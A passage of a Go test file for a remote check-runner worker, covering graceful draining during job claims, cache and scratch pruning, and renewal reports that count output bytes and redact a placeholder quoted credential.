	worker.BeginDrain()
	select {
	case err := <-done:
		t.Fatalf("RunLoop exited before in-flight job completed: %v", err)
	default:
	}
	close(release)
	if err := <-done; err != nil {
		t.Fatalf("RunLoop() error = %v, want nil", err)
	}
	if runs != 1 {
		t.Fatalf("runs = %d, want 1", runs)
	}
	if len(hub.completed) != 1 || hub.completed[0].ExitCode != 0 || hub.completed[0].FailureAttribution != "" {
		t.Fatalf("completed = %+v, want single clean completion", hub.completed)
	}
}

type blockingClaimHubClient struct {
	fakeHubClient
	claimEntered chan struct{}
	claimRelease chan struct{}
	claimCtx     context.Context
	claims       int
}

func (b *blockingClaimHubClient) ClaimNextRemoteCheckJob(ctx context.Context, req tracker.RemoteCheckJobClaimRequest) (tracker.RemoteCheckJob, bool, error) {
	b.claims++
	if b.claims == 1 {
		b.claimCtx = ctx
		close(b.claimEntered)
		select {
		case <-b.claimRelease:
		case <-ctx.Done():
			return tracker.RemoteCheckJob{}, false, ctx.Err()
		}
		return b.fakeHubClient.ClaimNextRemoteCheckJob(ctx, req)
	}
	return tracker.RemoteCheckJob{}, false, nil
}

func TestWorkerBeginDrainDoesNotCancelInFlightClaim(t *testing.T) {
	t.Parallel()
	bareDir, workDir := initTestRepo(t)
	spriteDir := filepath.Join(t.TempDir(), "sprite-claim-drain")
	if _, err := runGit(t.Context(), filepath.Dir(spriteDir), nil, "clone", bareDir, spriteDir); err != nil {
		t.Fatal(err)
	}
	headSHA, err := runGit(t.Context(), workDir, nil, "rev-parse", "HEAD")
	if err != nil {
		t.Fatal(err)
	}
	ref := "refs/detent/checks/claim-drain-test"
	if err := PushScratchRef(t.Context(), workDir, "origin", headSHA, ref); err != nil {
		t.Fatal(err)
	}

	synctest.Test(t, func(t *testing.T) {
		hub := &blockingClaimHubClient{
			fakeHubClient: fakeHubClient{
				job: tracker.RemoteCheckJob{
					JobID:               "chk_claim_drain",
					RequestedByRunnerID: "runner_req_1",
					HeadSHA:             headSHA,
					GitRef:              ref,
					Command:             "go test ./...",
					Status:              tracker.RemoteCheckJobStatusQueued,
				},
			},
			claimEntered: make(chan struct{}),
			claimRelease: make(chan struct{}),
		}
		var runs int
		worker := &Worker{
			Client:          hub,
			Checkout:        &WarmCheckout{Dir: spriteDir},
			RunnerID:        "runner_sprite_1",
			RunnerOS:        "linux",
			RunnerArch:      "amd64",
			AllowedCommands: []string{"go test ./..."},
			RunCommand: func(_ context.Context, _ string, _ []string, _ string) (int, string, error) {
				runs++
				return 0, "ok", nil
			},
		}

		done := make(chan error, 1)
		go func() {
			done <- worker.RunLoop(t.Context(), time.Millisecond)
		}()

		<-hub.claimEntered
		worker.BeginDrain()
		synctest.Wait()
		if err := hub.claimCtx.Err(); err != nil {
			t.Fatalf("BeginDrain canceled in-flight claim context: %v", err)
		}
		close(hub.claimRelease)

		if err := <-done; err != nil {
			t.Fatalf("RunLoop() error = %v, want nil", err)
		}
		if hub.claims != 1 || runs != 1 {
			t.Fatalf("claims=%d runs=%d, want 1/1", hub.claims, runs)
		}
		if len(hub.completed) != 1 || hub.completed[0].ExitCode != 0 || hub.completed[0].FailureAttribution != "" {
			t.Fatalf("completed = %+v, want single clean completion", hub.completed)
		}
	})
}

func TestWarmCheckoutPrunesCachesAndScratch(t *testing.T) {
	t.Parallel()
	base := t.TempDir()
	goTmp := filepath.Join(base, "gotmp")
	goCache := filepath.Join(base, "gocache")
	lintCache := filepath.Join(base, "golangci-lint-cache")

	seed := func(t *testing.T, goCacheSize int) {
		t.Helper()
		for _, dir := range []string{goTmp, goCache, lintCache} {
			if err := os.MkdirAll(dir, 0o700); err != nil {
				t.Fatal(err)
			}
		}
		if err := os.WriteFile(filepath.Join(goTmp, "leaked.tmp"), []byte("scratch"), 0o600); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(goCache, "blob"), make([]byte, goCacheSize), 0o600); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(lintCache, "lint.db"), []byte("lint"), 0o600); err != nil {
			t.Fatal(err)
		}
	}

	// Within limits: gotmp is wiped, gocache and lint cache are preserved.
	seed(t, 128)
	wc := &WarmCheckout{
		CacheBaseDir:    base,
		MaxGoCacheBytes: 1024,
		MinFreeBytes:    1024,
		FreeBytes:       func(string) (uint64, error) { return 4096, nil },
	}
	wc.pruneCachesIfNeeded()
	if _, err := os.Stat(filepath.Join(goTmp, "leaked.tmp")); !os.IsNotExist(err) {
		t.Fatalf("gotmp leaked file still exists: %v", err)
	}
	if _, err := os.Stat(filepath.Join(goCache, "blob")); err != nil {
		t.Fatalf("gocache should be preserved within limit: %v", err)
	}
	if _, err := os.Stat(filepath.Join(lintCache, "lint.db")); err != nil {
		t.Fatalf("lint cache should be preserved when disk space is healthy: %v", err)
	}

	// Over MaxGoCacheBytes: gocache is pruned, lint cache preserved.
	seed(t, 2048)
	wc.pruneCachesIfNeeded()
	if _, err := os.Stat(goCache); !os.IsNotExist(err) {
		t.Fatalf("gocache should be pruned when exceeding MaxGoCacheBytes: %v", err)
	}
	if _, err := os.Stat(filepath.Join(lintCache, "lint.db")); err != nil {
		t.Fatalf("lint cache should be preserved when disk space is healthy: %v", err)
	}

	// Low free disk space: both gocache and lint cache are pruned.
	seed(t, 128)
	wc.FreeBytes = func(string) (uint64, error) { return 512, nil }
	wc.pruneCachesIfNeeded()
	if _, err := os.Stat(goCache); !os.IsNotExist(err) {
		t.Fatalf("gocache should be pruned under low free disk space: %v", err)
	}
	if _, err := os.Stat(lintCache); !os.IsNotExist(err) {
		t.Fatalf("lint cache should be pruned under low free disk space: %v", err)
	}

	// CleanScratch removes gotmp after job completion.
	if err := os.MkdirAll(goTmp, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(goTmp, "after.tmp"), []byte("x"), 0o600); err != nil {
		t.Fatal(err)
	}
	wc.CleanScratch(t.Context())
	if _, err := os.Stat(goTmp); !os.IsNotExist(err) {
		t.Fatalf("CleanScratch should remove gotmp: %v", err)
	}
}

func TestWorkerRenewalCarriesLiveOutputAndSilentRenewalsOmitOutput(t *testing.T) {
	t.Parallel()
	bareDir, workDir := initTestRepo(t)
	spriteDir := filepath.Join(t.TempDir(), "sprite")
	if _, err := runGit(t.Context(), filepath.Dir(spriteDir), nil, "clone", bareDir, spriteDir); err != nil {
		t.Fatal(err)
	}
	headSHA, err := runGit(t.Context(), workDir, nil, "rev-parse", "HEAD")
	if err != nil {
		t.Fatal(err)
	}
	if err := PushScratchRef(t.Context(), workDir, "origin", headSHA, "refs/detent/checks/live-output"); err != nil {
		t.Fatal(err)
	}

	var observedShell strings.Builder
	shellExit, shellOut, shellErr := defaultShellCommandRunner(
		WithOutputObserver(t.Context(), func(p []byte) { observedShell.Write(p) }),
		workDir,
		nil,
		"printf 'stdout-line\\n'; printf 'stderr-line\\n' >&2",
	)
	if shellErr != nil || shellExit != 0 || !strings.Contains(shellOut, "stdout-line") || !strings.Contains(observedShell.String(), "stdout-line") || !strings.Contains(observedShell.String(), "stderr-line") {
		t.Fatalf("defaultShellCommandRunner live observer failed: exit=%d err=%v out=%q observed=%q", shellExit, shellErr, shellOut, observedShell.String())
	}

	synctest.Test(t, func(t *testing.T) {
		hub := &fakeHubClient{
			job: tracker.RemoteCheckJob{
				JobID:               "chk_live_output",
				HeadSHA:             headSHA,
				GitRef:              "refs/detent/checks/live-output",
				Command:             "make check-landing",
				RequestedByRunnerID: "runner_req_1",
				Status:              tracker.RemoteCheckJobStatusQueued,
			},
		}
		cmdStarted := make(chan struct{})
		emit := make(chan string, 1)
		finish := make(chan struct{})

		w := &Worker{
			Client:          hub,
			Checkout:        &WarmCheckout{Dir: spriteDir, CacheBaseDir: filepath.Join(t.TempDir(), "cache")},
			RunnerID:        "runner_sprite_live",
			RunnerOS:        "linux",
			RunnerArch:      "amd64",
			Capabilities:    []string{"gate"},
			AllowedCommands: []string{"make check-landing"},
			RenewInterval:   30 * time.Second,
			RunCommand: func(ctx context.Context, _ string, _ []string, _ string) (int, string, error) {
				observe := OutputObserverFromContext(ctx)
				if observe == nil {
					return 1, "", errors.New("missing output observer in context")
				}
				close(cmdStarted)
				var all strings.Builder
				for {
					select {
					case <-ctx.Done():
						return 1, all.String(), ctx.Err()
					case chunk := <-emit:
						all.WriteString(chunk)
						observe([]byte(chunk))
					case <-finish:
						return 0, all.String(), nil
					}
				}
			},
		}

		done := make(chan error, 1)
		go func() {
			_, runErr := w.RunOnce(t.Context())
			done <- runErr
		}()

		<-cmdStarted
		synctest.Wait()

		// Renewal before any output omits OutputSummary and OutputBytes.
		time.Sleep(30 * time.Second)
		synctest.Wait()
		hub.mu.Lock()
		if len(hub.renewals) != 1 || hub.renewals[0].OutputSummary != "" || hub.renewals[0].OutputBytes != 0 {
			hub.mu.Unlock()
			t.Fatalf("silent initial renewal must omit OutputSummary and OutputBytes, got %+v", hub.renewals)
		}
		hub.mu.Unlock()

		// Identical 8 KiB blocks at minutes 4, 8, and 12 advance OutputBytes monotonically
		// on each renewal without publishing live partial output text.
		repeatedBlock := strings.Repeat("still-running-check-output-line\n", 256)
		var wantBytes int64
		for _, label := range []string{"block-1", "block-2", "block-3"} {
			time.Sleep(3*time.Minute + 30*time.Second)
			synctest.Wait()
			emit <- repeatedBlock
			wantBytes += int64(len(repeatedBlock))
			synctest.Wait()
			time.Sleep(30 * time.Second)
			synctest.Wait()
			hub.mu.Lock()
			gotSummary := hub.job.OutputSummary
			gotBytes := hub.job.OutputBytes
			lastRenew := hub.renewals[len(hub.renewals)-1]
			hub.mu.Unlock()
			if gotSummary != "" || lastRenew.OutputSummary != "" || lastRenew.OutputTruncated || gotBytes != wantBytes || lastRenew.OutputBytes != wantBytes {
				t.Fatalf("renewal after %s must send OutputBytes without live output text: summary=%q gotBytes=%d wantBytes=%d lastRenew=%+v", label, gotSummary, gotBytes, wantBytes, lastRenew)
			}
		}

		// Partial quoted credential containing spaces across a renewal must never publish partial text.
		partialSecret := `TOKEN="first-part second-part`
		emit <- partialSecret
		wantBytes += int64(len(partialSecret))
		synctest.Wait()
		time.Sleep(30 * time.Second)
		synctest.Wait()
		hub.mu.Lock()
		secretRenew := hub.renewals[len(hub.renewals)-1]
		secretSummary := hub.job.OutputSummary
		secretBytes := hub.job.OutputBytes
		hub.mu.Unlock()
		if secretSummary != "" || secretRenew.OutputSummary != "" || secretRenew.OutputTruncated || secretBytes != wantBytes || secretRenew.OutputBytes != wantBytes {
			t.Fatalf("renewal during partial quoted credential must omit output text and report bytes: summary=%q renew=%+v gotBytes=%d wantBytes=%d", secretSummary, secretRenew, secretBytes, wantBytes)
		}
		tailSecret := " third-part\"\n"
		emit <- tailSecret
		wantBytes += int64(len(tailSecret))
		synctest.Wait()
		time.Sleep(30 * time.Second)
		synctest.Wait()

		// Subsequent silent renewal omits OutputSummary and OutputBytes and preserves last observed values.
		hub.mu.Lock()
		beforeSilent := hub.job.OutputSummary
		beforeSilentBytes := hub.job.OutputBytes
		hub.mu.Unlock()
		time.Sleep(30 * time.Second)
		synctest.Wait()
		hub.mu.Lock()
		silentRenew := hub.renewals[len(hub.renewals)-1]
		afterSilent := hub.job.OutputSummary
		afterSilentBytes := hub.job.OutputBytes
		hub.mu.Unlock()
		if silentRenew.OutputSummary != "" || silentRenew.OutputBytes != 0 || afterSilent != beforeSilent || afterSilentBytes != beforeSilentBytes || afterSilentBytes != wantBytes {
			t.Fatalf("silent renewal after output must omit OutputSummary/OutputBytes and preserve (%q, %d), got renew=%+v summary=%q bytes=%d", beforeSilent, beforeSilentBytes, silentRenew, afterSilent, afterSilentBytes)
		}

		close(finish)
		synctest.Wait()
		if err := <-done; err != nil {
			t.Fatalf("RunOnce() error = %v", err)
		}
		hub.mu.Lock()
		completed := hub.completed
		hub.mu.Unlock()
		if len(completed) != 1 || strings.Contains(completed[0].OutputSummary, "first-part") || strings.Contains(completed[0].OutputSummary, "second-part") || strings.Contains(completed[0].OutputSummary, "third-part") {
			t.Fatalf("completed output must redact full quoted credential, got %+v", completed)
		}
	})
}
